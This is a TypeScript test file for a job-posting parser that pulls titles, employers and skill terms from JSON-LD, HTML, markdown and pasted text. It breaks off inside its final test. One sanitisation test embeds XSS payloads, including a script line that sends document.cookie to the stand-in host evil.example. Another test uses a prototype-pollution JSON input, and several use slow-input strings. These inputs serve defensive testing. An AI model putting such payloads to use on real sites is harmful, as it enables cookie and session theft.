import assert from "node:assert/strict";
import { test } from "node:test";
import { parsePastedPosting, parsePosting } from "../../shared/posting.ts";
import type { ParsedPosting } from "../../shared/posting.ts";

function page(jsonLd: string, body = ""): string {
  return `<!doctype html><html><head><title>Jobs</title>
<script>window.dataLayer = [];</script>
<script type="application/ld+json">${jsonLd}</script>
</head><body>${body}</body></html>`;
}

const nursePosting = {
  "@context": "https://schema.org",
  "@type": "JobPosting",
  title: "Registered Nurse - Oncology",
  hiringOrganization: { "@type": "Organization", name: "Harbour Street Infirmary" },
  description:
    "<p>Harbour Street Infirmary is a friendly teaching hospital.</p><h3>Requirements</h3><ul>" +
    "<li>NMC Registration</li><li>Experience in <strong>oncology</strong> and palliative care</li>" +
    "<li>IV therapy and wound care</li><li>Good communication skills</li><li>Epic or Cerner</li></ul>" +
    "<h3>Benefits</h3><ul><li>Pension and a Blue Light Card</li></ul>",
};

function checkShape(posting: ParsedPosting): void {
  assert.ok(posting.terms.length <= 24);
  assert.equal(new Set(posting.terms).size, posting.terms.length);
  for (const text of [posting.title ?? "", posting.employer ?? "", ...posting.terms]) {
    assert.ok(!/[<>\u0000-\u001f]/.test(text), `markup or control characters left in: ${text}`);
  }
  assert.ok((posting.title ?? "").length <= 120);
  assert.ok((posting.employer ?? "").length <= 80);
  for (const term of posting.terms) assert.ok(term.split(" ").length <= 4 && term.length <= 48, term);
}

test("parsePosting reads a JobPosting from JSON-LD", () => {
  const posting = parsePosting({ html: page(JSON.stringify(nursePosting)), markdown: "# Something else", url: null });
  checkShape(posting);
  assert.equal(posting.source, "jsonld");
  assert.equal(posting.title, "Registered Nurse - Oncology");
  assert.equal(posting.employer, "Harbour Street Infirmary");
  for (const term of ["NMC Registration", "oncology", "palliative care", "IV therapy", "wound care", "Epic", "Cerner"]) {
    assert.ok(posting.terms.includes(term), `missing ${term} in ${posting.terms.join(" | ")}`);
  }
});

test("parsePosting puts specific terms first and leaves out the employer and the title", () => {
  const posting = parsePosting({ html: page(JSON.stringify(nursePosting)) });
  assert.equal(posting.terms[0], "NMC Registration", "a certificate is the most specific");
  assert.equal(posting.terms.at(-1), "communication skills", "a general skill is the least specific");
  assert.ok(!posting.terms.some((term) => /harbour|infirmary|registered nurse/i.test(term)));
});

test("parsePosting finds the JobPosting in arrays, @graph and typed lists", () => {
  const organisation = { "@type": "Organization", name: "Not the job" };
  const shapes = [
    [organisation, nursePosting],
    { "@context": "https://schema.org", "@graph": [organisation, { "@type": "WebPage" }, nursePosting] },
    { ...nursePosting, "@type": ["JobPosting", "Thing"] },
    { "@type": "WebPage", mainEntity: nursePosting },
    { "@type": "ItemList", itemListElement: [{ "@type": "ListItem", item: nursePosting }] },
    { ...nursePosting, "@type": "https://schema.org/JobPosting" },
  ];
  for (const shape of shapes) {
    const posting = parsePosting({ html: page(JSON.stringify(shape)) });
    assert.equal(posting.source, "jsonld");
    assert.equal(posting.title, "Registered Nurse - Oncology");
    assert.ok(posting.terms.includes("wound care"));
  }
});

test("parsePosting reads a description that is escaped HTML", () => {
  const escaped = nursePosting.description.replaceAll("<", "&lt;").replaceAll(">", "&gt;");
  const twice = escaped.replaceAll("&", "&amp;");
  for (const description of [escaped, twice]) {
    const posting = parsePosting({ html: page(JSON.stringify({ ...nursePosting, description })) });
    checkShape(posting);
    assert.ok(posting.terms.includes("palliative care"), posting.terms.join(" | "));
    assert.equal(posting.terms[0], "NMC Registration");
  }
});

test("parsePosting repairs common JSON damage", () => {
  const good = JSON.stringify(nursePosting);
  const damaged = [
    good.replace(/}$/, ",}"),
    good.replace('"title"', '\n\t"title"').replace("friendly teaching", "friendly\nteaching"),
    `<!--${good}-->`,
    `//<![CDATA[\n${good}\n//]]>`,
  ];
  for (const jsonLd of damaged) {
    const posting = parsePosting({ html: page(jsonLd) });
    assert.equal(posting.source, "jsonld", jsonLd.slice(0, 40));
    assert.equal(posting.employer, "Harbour Street Infirmary");
    assert.ok(posting.terms.includes("Cerner"));
  }
});

test("parsePosting falls back to markdown when the JSON-LD cannot be used", () => {
  const markdown = [
    "[Skip to content](https://example.com/#main)",
    "# Warehouse Operative at Castleford Distribution",
    "![logo](https://example.com/logo.png)",
    "## About us",
    "We move parcels and care about Python.",
    "## About the job",
    "The office keeps its lists in Excel.",
    "## What you'll need",
    "- A **forklift licence** (counterbalance)",
    "- Order picking with [RF scanners](https://example.com/rf)",
    "- Manual handling",
    "## Benefits",
    "- Free parking",
  ].join("\n");
  const unusable = [
    '{"@type":"JobPosting","title":"Broken',
    JSON.stringify({ "@type": "Organization", name: "No job here" }),
    "",
  ];
  for (const jsonLd of unusable) {
    const posting = parsePosting({ html: page(jsonLd), markdown, url: "https://example.com/jobs/1" });
    checkShape(posting);
    assert.equal(posting.source, "markdown");
    assert.equal(posting.title, "Warehouse Operative");
    assert.equal(posting.employer, "Castleford Distribution");
    assert.deepEqual(posting.terms.slice(0, 4).sort(), ["Manual handling", "Order picking", "RF scanners", "forklift licence"]);
    assert.equal(posting.terms.at(-1), "Excel", "terms outside the requirements rank last");
    assert.ok(!posting.terms.includes("Python"), "what the employer says about itself is not asked for");
  }
});

test("parsePosting keeps the JSON-LD title when the terms come from markdown", () => {
  const bare = { "@type": "JobPosting", title: "Sous Chef", hiringOrganization: "The Copper Kettle" };
  const posting = parsePosting({ html: page(JSON.stringify(bare)), markdown: "Requirements:\n- HACCP\n- Menu planning" });
  assert.equal(posting.title, "Sous Chef");
  assert.equal(posting.employer, "The Copper Kettle");
  assert.deepEqual(posting.terms, ["Menu planning", "HACCP"]);
});

test("parsePosting picks the posting that matches the address", () => {
  const other = { ...nursePosting, title: "Porter", url: "https://example.com/jobs/7" };
  const wanted = { ...nursePosting, title: "Midwife", url: "https://www.example.com/jobs/9/" };
  const html = page(JSON.stringify([other, wanted]));
  assert.equal(parsePosting({ html, url: "https://example.com/jobs/9?source=feed" }).title, "Midwife");
  assert.equal(parsePosting({ html, url: "https://example.com/jobs/404" }).title, "Porter");
});

test("parsePosting reads schema.org fields beside the description", () => {
  const posting = parsePosting({
    html: page(
      JSON.stringify({
        "@type": "JobPosting",
        title: "Accounts Assistant",
        hiringOrganization: "Fenwick & Lowe LLP",
        skills: ["Xero", { "@type": "DefinedTerm", name: "Bank reconciliation" }],
        qualifications: "AAT Level 3 or part-qualified ACCA",
        educationRequirements: { "@type": "EducationalOccupationalCredential", credentialCategory: "bachelor degree" },
        experienceRequirements: { "@type": "OccupationalExperienceRequirements", monthsOfExperience: 24 },
        description: "Join our team.",
      }),
    ),
  });
  assert.equal(posting.employer, "Fenwick & Lowe LLP");
  for (const term of ["Xero", "Bank reconciliation", "AAT Level 3", "ACCA", "bachelor degree"]) {
    assert.ok(posting.terms.includes(term), `missing ${term} in ${posting.terms.join(" | ")}`);
  }
});

test("parsePosting caps the terms at 24", () => {
  const skills = [
    "Python", "JavaScript", "TypeScript", "Java", "Kotlin", "Scala", "SQL", "HTML", "CSS", "Angular", "Django",
    "Laravel", "GraphQL", "Docker", "Kubernetes", "Terraform", "Ansible", "Jenkins", "Git", "Linux", "MySQL",
    "MongoDB", "Redis", "Kafka", "Selenium", "Agile", "Scrum", "Jira", "Android", "Flutter", "Grafana",
  ];
  const posting = parsePosting({ html: page(JSON.stringify({ "@type": "JobPosting", title: "Developer", skills })) });
  assert.equal(posting.terms.length, 24);
  checkShape(posting);
});

test("parsePosting strips markup and scripts from hostile fields", () => {
  const hostile = {
    "@type": "JobPosting",
    title: '<img src=x onerror="alert(1)">Cashier<script>alert(2)</script>',
    hiringOrganization: { name: "Northgate &lt;b&gt;Stores&lt;/b&gt; \u202e\u0000" },
    description:
      '<style>li{color:red}</style><p onclick="steal()">Cash handling &amp; till operation</p>' +
      "<script>document.location='https://evil.example/?c='+document.cookie</script>" +
      "&lt;script&gt;alert(3)&lt;/script&gt; Loss prevention <a href=\"javascript:alert(4)\">Upselling</a>",
  };
  // A site that embeds JSON safely writes "<" as \u003c, so the script element is not cut short.
  const posting = parsePosting({ html: page(JSON.stringify(hostile).replaceAll("<", "\\u003c")) });
  checkShape(posting);
  assert.equal(posting.source, "jsonld");
  assert.equal(posting.title, "Cashier");
  assert.equal(posting.employer, "Northgate Stores");
  assert.deepEqual([...posting.terms].sort(), ["Cash handling", "Loss prevention", "Upselling", "till operation"]);

  // Written raw, the first </script> ends the element, as it does in a browser. Nothing leaks.
  const cut = parsePosting({ html: page(JSON.stringify(hostile)), markdown: "# Cashier\nCash handling" });
  checkShape(cut);
  assert.equal(cut.source, "markdown");
  assert.deepEqual(cut.terms, ["Cash handling"]);
});

test("parsePosting ignores wrong types and reserved keys", () => {
  const odd = [
    { "@type": "JobPosting", title: { toString: "x" }, hiringOrganization: 42, description: ["Python", ["SQL"], null, 7] },
    { "@type": "JobPosting", title: null, description: null, skills: { name: { name: { name: { name: "Docker" } } } } },
    JSON.parse('{"@type":"JobPosting","__proto__":{"title":"Polluted"},"constructor":{"prototype":{"x":1}},"title":"Chef"}'),
    { "@type": 7, title: "Not a posting" },
    "JobPosting",
    null,
    [[[[[[[[[[nursePosting]]]]]]]]]],
  ];
  for (const value of odd) {
    const posting = parsePosting({ html: page(JSON.stringify(value)) });
    checkShape(posting);
  }
  assert.equal(({} as Record<string, unknown>)["title"], undefined, "nothing was added to Object.prototype");
  const first = parsePosting({ html: page(JSON.stringify(odd[0])) });
  assert.equal(first.title, null);
  assert.equal(first.employer, null);
  assert.deepEqual(first.terms.sort(), ["Python", "SQL"]);
});

test("parsePosting finishes quickly on input built to be slow", () => {
  const slow: { html?: string; markdown?: string }[] = [
    { html: "<".repeat(1_000_000) },
    { html: "<script>".repeat(150_000) },
    { html: "<script type='application/ld+json'>".repeat(40_000) },
    { html: `<script type="application/ld+json">${"[".repeat(250_000)}</script>` },
    { html: `<script type="application/ld+json">${'{"@graph":'.repeat(20_000)}1${"}".repeat(20_000)}</script>` },
    { html: `<script type="application/ld+json">{"a":1${", ".repeat(100_000)}}</script>` },
    { html: `<script type="application/ld+json">${JSON.stringify({ "@type": "JobPosting", description: "&lt;".repeat(100_000) })}</script>` },
    { html: "&".repeat(1_000_000) },
    { html: "<p".repeat(300_000) },
    { markdown: "![".repeat(100_000) },
    { markdown: "[a](".repeat(50_000) },
    { markdown: "**".repeat(100_000) },
    { markdown: `# ${" ".repeat(150_000)}x` },
    { markdown: "#\n".repeat(100_000) },
    { markdown: `${"a ".repeat(90_000)}at B` },
    { markdown: "About ".repeat(30_000) },
    { markdown: "Certified ".repeat(20_000) },
    { markdown: "requirements: ".repeat(15_000) },
  ];
  for (const input of slow) {
    const started = performance.now();
    const posting = parsePosting({ ...input, url: "https://example.com/" });
    const elapsed = performance.now() - started;
    assert.ok(elapsed < 4000, `${(input.html ?? input.markdown ?? "").slice(0, 30)} took ${Math.round(elapsed)} ms`);
    checkShape(posting);
    const pasted = parsePastedPosting(input.markdown ?? input.html ?? "");
    checkShape(pasted);
  }
});

test("parsePosting returns an empty result for empty input", () => {
  for (const input of [{}, { html: null, markdown: null, url: null }, { html: "", markdown: "   " }]) {
    assert.deepEqual(parsePosting(input), { title: null, employer: null, terms: [], source: "markdown" });
  }
  assert.deepEqual(parsePastedPosting(""), { title: null, employer: null, terms: [], source: "pasted" });
});

test("parsePosting reads the page text when there is no markdown", () => {
  const html =
    "<html><body><h1>Electrician</h1><h2>Requirements</h2><ul><li>18th Edition</li><li>ECS Card</li></ul></body></html>";
  const posting = parsePosting({ html });
  assert.equal(posting.title, "Electrician");
  assert.deepEqual(posting.terms, ["18th Edition", "ECS Card"]);
});

test("parsePastedPosting reads a pasted posting", () => {
  const posting = parsePastedPosting(
    [
      "Primary School Teacher",
      "Company: Oakfield Primary School",
      "",
      "About the role",
      "You will teach a Year 4 class of 30.",
      "",
      "Essential:",
      "• Qualified Teacher Status (QTS)",
      "• Strong behaviour management and lesson planning",
      "• Experience of phonics at Key Stage 2",
      "",
      "Desirable:",
      "• Forest School training, Makaton",
      "",
      "Salary: M1 to M6",
    ].join("\r\n"),
  );
  checkShape(posting);
  assert.equal(posting.source, "pasted");
  assert.equal(posting.title, "Primary School Teacher");
  assert.equal(posting.employer, "Oakfield Primary School");
  for (const term of ["Qualified Teacher Status", "behaviour management", "lesson planning", "phonics", "Key Stage 2"]) {
    assert.ok(posting.terms.includes(term), `missing ${term} in ${posting.terms.join(" | ")}`);
  }
  assert.equal(posting.terms[0], "Qualified Teacher Status");
  assert.ok(!posting.terms.some((term) => /oakfield/i.test(term)));
});

test("parsePastedPosting reads labelled lines and a title with its employer", () => {
  const labelled = parsePastedPosting("Position: Sous Chef\nEmployer - The Copper Kettle\nMust have HACCP.");
  assert.equal(labelled.title, "Sous Chef");
  assert.equal(labelled.employer, "The Copper Kettle");
  assert.deepEqual(labelled.terms, ["HACCP"]);

  const placed = parsePastedPosting("Barista at Blue Heron Coffee\nLatte art and cash handling.");
  assert.equal(placed.title, "Barista");
  assert.equal(placed.employer, "Blue Heron Coffee");
  assert.deepEqual(placed.terms.sort(), ["Latte art", "cash handling"]);

  const sentence = parsePastedPosting("We are hiring a nurse to join our ward in Leeds from next month.\nWound care.");
  assert.equal(sentence.title, null, "an opening sentence is not a title");
});

// The next pages are invented, and shaped like the ones job boards serve.

test("parsePosting reads the heading of a page, not its menu or its cookie notice", () => {
  const html = `<html><head><title>Job Advert</title></head><body>
<h2>Cookies on this site</h2><p>We'd like to use analytics cookies. See Google Analytics.</p>
<ul><li>Home</li><li>English</li><li>Welsh</li></ul>
<h1>Community Dental Nurse</h1><p>Apply for this job</p>
<h2>Job summary</h2><p>You will help with home visits.</p>
<h2>Person specification</h2><h3>Essential</h3><ul><li>Infection control</li><li>Evidence of triage</li></ul>
<h2>Employer details</h2><h3>Employer name</h3><p>Penhallow Vale NHS Trust</p>
<p>This post is subject to the Rehabilitation of Offenders Act, formerly checked by the CRB.</p>
</body></html>`;
  const posting = parsePosting({ html });
  checkShape(posting);
  assert.equal(posting.title, "Community Dental Nurse");
  assert.equal(posting.employer, "Penhallow Vale NHS Trust");
  assert.deepEqual(posting.terms, ["Infection control", "triage", "home visits"]);
});

test("parsePastedPosting stops at the application form", () => {
  const posting = parsePastedPosting(
    [
      "Job Application for Account Manager, Retail at Corvane",
      "Back to jobs",
      "What you\u2019ll do at Corvane:",
      "Lead contract negotiation with a designer and a lawyer",
      "We\u2019d love to hear from you if you have:",
      "Experience of pipeline management in SaaS",
      "Pay and benefits",
      "Mental health days and an HRA",
      "Corvane is an equal opportunity employer, regardless of race. Secretary of Labor. VEVRAA.",
      "Apply for this job",
      "indicates a required field",
      "LinkedIn Profile",
      "Powered by Greenhouse",
    ].join("\n"),
  );
  assert.equal(posting.title, "Account Manager, Retail");
  assert.equal(posting.employer, "Corvane");
  assert.deepEqual(posting.terms, ["contract negotiation", "pipeline management", "SaaS"]);
});

test("parsePastedPosting finds the title in a whole copied page", () => {
  const posting = parsePastedPosting(
    [
      "Jobs",
      "Sign in",
      "Kitchen Assistant",
      "Head Chef",
      "The Gilded Turnip",
      "Head Chef",
      "12 December by The Gilded Turnip",
      "What we'd love from you:",
      "Menu planning",
      "What\u2019s in it for you:",
      "A quarterly BONUS and Wellbeing support",
    ].join("\n"),
  );
  assert.equal(posting.title, "Head Chef");
  assert.equal(posting.employer, "The Gilded Turnip");
  assert.deepEqual(posting.terms, ["Menu planning"]);
});

function termsAsked(...lines: string[]): string[] {
  return parsePastedPosting(lines.join("\n")).terms;
}

test("words about filling the vacancy are not terms, unless the job is in recruitment", () => {
  const lines = [
    "Requirements:",
    "- Stock control and cash handling",
    "- We are recruiting now, and our recruitment process has two interviews",
    "- Our Talent Acquisition team is committed to diversity and inclusion",
    "- You may use AI tools to write your application",
  ];
  assert.deepEqual(termsAsked("Shop Manager", ...lines), ["Stock control", "cash handling"]);
  const recruiter = termsAsked("Recruitment Consultant", "Requirements:", "- Talent acquisition and headhunting");
  assert.deepEqual(recruiter, ["Talent acquisition", "headhunting"]);
});

test("a line of offers under the requirements asks for nothing", () => {
  const lines = ["Requirements:", "- Stock control and cash handling", "We offer free tutoring and a home office budget", "Perks: First Aid training, pilates"];
  assert.deepEqual(termsAsked("Shop Manager", ...lines), ["Stock control", "cash handling"]);
});

test("other people's titles and teams are not terms, but a registration is", () => {
  const terms = termsAsked(
    "Ward Clerk",
    "Requirements:",
    "- Work with Site Managers, Nurses and the Headteacher",
    "- Help the Community Nursing teams",
    "- Diary management",
  );
  assert.deepEqual(terms, ["Diary management"]);
  assert.deepEqual(termsAsked("Ward Lead", "Requirements:", "- RN with triage experience"), ["triage", "RN"]);
});

test("an unknown acronym counts only as a list item of its own", () => {
  const terms = termsAsked(
    "Analyst",
    "Requirements:",
    "- Xero, QXTR and SQL",
    "- Leaving under the Friendly Exit Scheme (FEXS)",
    "- Reports to the ZBCD each month across EMEA",
    "- #LoveYourWork with PlanGrid at NatWest or the NHS",
  );
  assert.deepEqual(terms, ["Xero", "QXTR", "SQL", "PlanGrid"]);
});

test("soft skills come last, two at most, and near repeats are dropped", () => {
  const terms = termsAsked(
    "Marketing Assistant",
    "Requirements:",
    "- Communication, teamwork, punctuality and attention to detail",
    "- Good communication skills",
    "- Digital marketing and email marketing with the Marketing department",
  );
  assert.deepEqual(terms, ["Digital marketing", "email marketing", "Communication", "teamwork"]);
});

test("ordinary words at the start of a sentence are not tools", () => {
  const terms = termsAsked(
    "Clerk",
    "Requirements:",
    "- Excel in a busy office",
    "- Go above and beyond for visitors",
    "- Picking the right words",
    "- Outlook and typing",
    "- GCSE English and Maths",
  );
  assert.deepEqual(terms, ["Outlook", "typing", "GCSE"]);
});

test("working hours are not rota planning", () => {
  assert.deepEqual(termsAsked("Porter", "Requirements:", "- Shifts on a rota basis", "- Manual handling"), ["Manual handling"]);
  assert.deepEqual(termsAsked("Bar Manager", "Requirements:", "- Writing staff rotas"), ["staff rotas"]);
});

test("a wiring standard is not a science degree", () => {
  const terms = termsAsked("Electrician", "Requirements:", "- B.S. 7671 and BS EN ISO 9606", "- Must be able to drive");
  assert.deepEqual([...terms].sort(), ["BS 7671", "ISO 9606", "driving licence"]);
});

test("what the employer says of itself is read only when little else is found", () => {
  const employer = ["About Tidewell", "Tidewell is known for charity fundraising and Python."];
  const short = termsAsked("Fundraiser", "Your role:", "Resilience is a must.", ...employer);
  assert.deepEqual(short, ["charity fundraising", "Resilience"]);
  const long = termsAsked("Clerk", "Your role:", "Typing, filing, data entry, scanning and photocopying.", ...employer);
  assert.ok(!long.includes("charity fundraising"), long.join(" | "));
});

test("a check paid for by the employer is still needed", () => {
  const terms = termsAsked("Carer", "Requirements:", "- Personal care", "Benefits", "- We pay for your DBS check and dental care");
  assert.deepEqual(terms, ["Personal care", "DBS check"]);
});

test("headings that end in dots or start with an emoji still open a section", () => {
  const terms = termsAsked(
    "Designer",
    "We\u2019d love to hear from you if you know\u2026",
    "- Prototyping",
    "\ud83c\udf81 What\u2019s in it for you",
    "- Mental health days",
  );
  assert.deepEqual(terms, ["Prototyping"]);
});

test("what a posting says it wants knowledge of is a term, even for a job no list knows", () => {
  const terms = termsAsked(
    "Saddler",
    "Requirements:",
    "- Knowledge of leather stitching and the wider market",
    "- Experience in knot tying, within the fishing industry",
  );
  assert.deepEqual(terms, ["leather stitching", "knot tying"]);
  const vague = termsAsked(
    "Saddler",
    "Requirements:",
    "- Experience in a similar role",
    "- Experience of working as part of a team",
    "- Knowledge of our products",
    "- Experience in retail environments",
    "- Understanding of health and safety legislation",
  );
  assert.deepEqual(vague, ["health and safety"]);
});

test("the duties of common jobs are read", () => {
  const cases: [string, string, string[]][] = [
    ["Security Officer", "CCTV monitoring, access control and foot patrols", ["CCTV monitoring", "access control", "foot patrols"]],
    ["Estate Agent", "Property viewings, tenant referencing and rent collection", ["Property viewings", "tenant referencing", "rent collection"]],
    ["Joiner", "1st fix, door hanging and UPVC", ["1st fix", "door hanging", "UPVC"]],
    ["Lab Technician", "HPLC, sample preparation and microbiology", ["sample preparation", "HPLC", "microbiology"]],
    ["Translator", "Post-editing, subtitling and CAT tools", ["CAT tools", "Post-editing", "subtitling"]],
    ["Optician", "Sight tests, contact lenses and GOC registration", ["GOC registration", "Sight tests", "contact lenses"]],
    ["Farm Hand", "Milking, tractor driving and livestock", ["tractor driving", "Milking", "livestock"]],
    ["Architect", "Building control, working drawings and ARB registration", ["ARB registration", "Building control", "working drawings"]],
  ];
  for (const [title, duties, expected] of cases) {
    assert.deepEqual(termsAsked(title, "Requirements:", `- ${duties}`), expected, title);
  }
});

test("headings that name the role, and headings with their text on the same line, open a section", () => {
  const named = termsAsked(
    "Sales Negotiator",
    "Why Join Us as a Sales Negotiator?",
    "- Free yoga",
    "Your Role as a Sales Negotiator",
    "- Property viewings and sales progression",
    "Why Harbourside?",
    "- Pilates and eye tests",
  );
  assert.deepEqual(named, ["Property viewings", "sales progression"]);
  const sameLine = termsAsked(
    "Dental Nurse",
    "What we offer",
    "- Free eye tests",
    "Key Responsibilities - all duties are supervised at first and in line with your level of training so far.",
    "- Chairside assistance and decontamination",
  );
  assert.deepEqual(sameLine, ["Chairside assistance", "decontamination"]);
});

test("AI in the employer's hiring is not a skill, but AI in the work is", () => {
  const cleaner = termsAsked("Cleaner", "Requirements:", "- Mopping and dusting", "- We do not use AI in our shortlisting");
  assert.deepEqual(cleaner, ["Mopping", "dusting"]);
  assert.deepEqual(termsAsked("Developer", "Requirements:", "- Build AI applications in Python"), ["AI", "Python"]);
});

test("the employer's own schemes, invitations and history are not terms", () => {
  const terms = termsAsked(
    "Clerk",
    "Our award-winning team has a podcast production studio.",
    "Requirements:",
    "- Filing, typing, scanning, data entry and photocopying",
    "- Follow us on social media",
    "- WeShare and the BrightHomes scheme",
    "- Relevant Qualification or Advanced Certificate",
    "- Reporting to the Administration Manager",
    "- An interest in the wellbeing of residents",
    "Rota:",
    "Week 1",
  );
  assert.deepEqual(terms, ["data entry", "Filing", "typing", "scanning", "photocopying"]);
});

test("the employer comes from the page title or the opening sentence", () => {
  const body = "<h1>Data Engineer</h1><h2>Requirements</h2><ul><li>Kafka</li></ul>";
  const titled = parsePosting({ html: `<title>Job Application for Data Engineer at Corvane</title>${body}` });
  assert.equal(titled.employer, "Corvane");
  const sentence = parsePastedPosting("Data Engineer\nAs a Data Engineer at Corvane Labs, you will look after Kafka.");
  assert.equal(sentence.employer, "Corvane Labs");
});

test("a fact line does not hide the text after it, and benefits are read when nothing else is there", () => {
  const facts = parsePastedPosting("Cashier\nSalary: 24,000\nLocation: Leeds\nCash handling on a busy till.");
  assert.deepEqual(facts.terms, ["Cash handling"]);
  const onlyBenefits = parsePastedPosting("Payroll Clerk\nBenefits\nWork with Xero and SAP every day.");
  assert.deepEqual([...onlyBenefits.terms].sort(), ["SAP", "Xero"]);
});

test("people and the places they live are no terms", () => {
  const { terms } = parsePastedPosting(
    "Plumber\nRequirements\n- Experience in people's homes\n- Experience with cardiac surgical patients\n- Experience with unvented cylinders",
  );
  assert.ok(terms.length > 0);
  assert.ok(!terms.some((term) => /homes|patients/i.test(term)), terms.join(", "));
});

// The next tests are for the reader of phrases, with invented lines.

function askedOf(...lines: string[]): string[] {
  return termsAsked("Worker", "Requirements:", ...lines.map((line) => `- ${line}`));
}

test("a length of time is never part of a term", () => {
  assert.deepEqual(askedOf("5+ years building timber sheds"), ["timber sheds"]);
  assert.deepEqual(askedOf("6 months to 1 year experience operating dough mixers"), ["operating dough mixers"]);
});

test("a number that belongs to a name is kept, and an amount is no term", () => {
  assert.deepEqual(askedOf("Knowledge of 3D scanning and 2nd Edition weaving standards"), ["2nd Edition weaving standards", "3D scanning"]);
  assert.deepEqual(askedOf("Experience with 12 tonne diggers"), []);
});

test("verbs do not start a term, in the duties or in a list of things done", () => {
  assert.deepEqual(askedOf("Settle supplier invoices"), ["supplier invoices"]);
  assert.deepEqual(askedOf("Experience hanging doors, grouting tiles and lacquering floors"), []);
  assert.deepEqual(askedOf("Experience lacquering oak beams and hanging sash windows"), ["oak beams", "sash windows"]);
  assert.deepEqual(askedOf("So teams design for real people, and it will outlive single designs"), []);
});

test("a line in capitals is read like any other", () => {
  const terms = termsAsked("DRIVER", "WHAT YOU'LL DO", "RESPONSIBLE FOR TRAILER INSPECTIONS AND FOR LOAD PLANNING", "KNOWLEDGE OF PULLEY SYSTEMS");
  assert.deepEqual([...terms].sort(), ["LOAD PLANNING", "PULLEY SYSTEMS", "TRAILER INSPECTIONS"]);
});

test("requirements are found however late they stand in one long paragraph", () => {
  const talk = "We like a calm day and good people around us. ".repeat(60);
  const terms = termsAsked(`Boat builder wanted. ${talk}You need experience with cedar planking, epoxy resins and hull fairing.`);
  assert.deepEqual(terms, ["cedar planking", "epoxy resins", "hull fairing"]);
});

test("plain words count only in a list with something surer", () => {
  assert.deepEqual(askedOf("Comfortable with mud, wasps and ladders"), []);
  assert.deepEqual(askedOf("Experience with bay windows, roof lanterns and cornices"), ["bay windows", "roof lanterns", "cornices"]);
});

test("people, places and states are no terms", () => {
  assert.deepEqual(askedOf("Experience with toddlers, teenagers and overseas tourists"), []);
  assert.deepEqual(askedOf("Familiar with Netherby, Ashford and Leeds"), []);
  assert.deepEqual(askedOf("Licensed in one of these states: OH, GA, MD or UT", "Based in Millbrook, DE"), []);
  assert.deepEqual(askedOf("Experience in the U.S. and D.C."), []);
});

test("a licence is found by the work it is for", () => {
  assert.deepEqual(askedOf("Valid state beekeeper license", "Current upholstery certificate"), ["beekeeper license", "upholstery certificate"]);
  assert.deepEqual(askedOf("Must be a licensed plumber"), ["licensed plumber"]);
  assert.deepEqual(askedOf("Work beside a licensed plumber", "Minimum qualification", "Relevant certification"), []);
});

test("an unknown name is found beside an ordinary word", () => {
  assert.deepEqual(askedOf("Knowledge of QXTR rules and VZKL regulations"), ["QXTR", "VZKL"]);
  assert.deepEqual(askedOf("You know Plover Desk inside out"), ["Plover Desk"]);
  assert.deepEqual(askedOf("QXTR's, HMI's and hoists"), ["QXTR", "HMI"]);
});

test("a piece of a longer name or word is no term", () => {
  assert.deepEqual(askedOf("Studies of hepatitis C", "Support for the Marlow R"), []);
  assert.deepEqual(askedOf("Cross-disciplinary work", "Renewal: after twelve months"), []);
  assert.deepEqual(askedOf("Outreach to a Great Employer\u2122 and Certified\u2122 partner"), []);
});

test("what is not needed is no term, but a wish is", () => {
  assert.deepEqual(askedOf("Experience in Java is not required", "No sales experience is needed", "Not required: a PhD"), []);
  assert.deepEqual(askedOf("3 years of joinery (does not include upholstery)"), ["joinery"]);
  assert.deepEqual(askedOf("Rust is helpful but not required"), ["Rust"]);
  assert.deepEqual(askedOf("Java is not needed but Kotlin is"), ["Kotlin"]);
});

test("pay, perks and the law after the last list ask for nothing", () => {
  const closing = [
    "Your pay is based on skills, experience and relevant education.",
    "Applicants with conviction records will be considered.",
    "Tell us if you need an accommodation and send your CV to Req. # K77-1201.",
    "We never ask for a fee for recruitment or training.",
    "Orchard Tools, Inc. (NYSE: ORCH) makes ladders. Visit our ToolTalk page.",
    "Medical, dental and vision cover",
    "Virtual onboarding, FitPass and tuition reimbursement",
  ];
  assert.deepEqual(askedOf("Stock control", ...closing), ["Stock control"]);
});

test("duties about leave and insurance do not end the list of duties", () => {
  const terms = termsAsked("Office Clerk", "Duties", "Track paid leave for forty staff", "Sell gym membership", "Bookkeeping in Xero", "Minute taking");
  assert.deepEqual(terms, ["Minute taking", "Bookkeeping", "Xero"]);
});

test("only the item about the right to work is left out", () => {
  assert.deepEqual(askedOf("Forklift licence, first aid and the right to work in the UK"), ["Forklift licence", "first aid"]);
  assert.deepEqual(askedOf("Forklift licence, clean criminal record and stock control"), ["Forklift licence", "stock control"]);
  const paragraph = termsAsked("Roofer wanted. Must have a CSCS card and know scaffolding. Please call Ann about FEXS.");
  assert.deepEqual(paragraph, ["CSCS card", "scaffolding"]);
  assert.deepEqual(askedOf("Stock control and a CSCS card. We give 28 days holiday."), ["CSCS card", "Stock control"]);
});

test("exposure to noise or dust is no skill", () => {
  assert.deepEqual(askedOf("Occasional exposure to noise, dust and fumes", "Welding"), ["Welding"]);
});

test("a skill that opens two sentences is not the employer's name", () => {
  const talk = "Massage is our passion. Massage has been part of our spa for years.";
  assert.ok(termsAsked("Therapist", talk, "Requirements:", "- Massage and waxing").includes("Massage"));
});

test("a long first line gives its first part as the title", () => {
  const title = "Night Porter - four shifts a week, free meals, staff rooms and a bonus after the summer season - Ambleside";
  assert.equal(parsePastedPosting(`${title}\nRequirements:\n- Manual handling`).title, "Night Porter");
});

test("a tag inside a word does not split it, and lost line breaks are put back", () => {
  const html = "<h1>Developer</h1><h2>Requirements</h2><ul><li>P<span>ython</span> and T<b>erraform</b></li></ul>";
  assert.deepEqual(parsePosting({ html }).terms, ["Python", "Terraform"]);
  assert.deepEqual(askedOf("Degree in a related fieldPrevious experience with Kafka"), ["Kafka"]);
});

test("long hostile lines are read in under a second", () => {
  const pieces = ["experience with sash windows, ", "TX, OH, ", "electrician license ", "no degree ", "do not require ", "exposure to ", "pay is based ", "good ", "# ", "U.S.", "(es)", "fieldPrevious ", "teams design "];
  for (const piece of pieces) {
    const text = `Worker\nRequirements:\n${piece.repeat(Math.ceil(200_000 / piece.length))}`;
    const started = performance.now();
    checkShape(parsePastedPosting(text));
    const elapsed = performance.now() - started;
    assert.ok(elapsed < 1000, `${piece} took ${Math.round(elapsed)} ms`);
  }
});

test("half sentences do not come out as terms", () => {
  const lines = [
    "Work out why a prototype isn\u2019t behaving, or a script won\u2019t start",
    "Experience in a fast paced bakery",
    "Improve your team's work with Figma",
    "Experience with stock plans and associated rotas",
    "Experience writing firewall rules targeting 1000s of hosts",
  ];
  const { terms } = parsePastedPosting(`Shift Planner\n\nRequirements\n${lines.join("\n")}`);
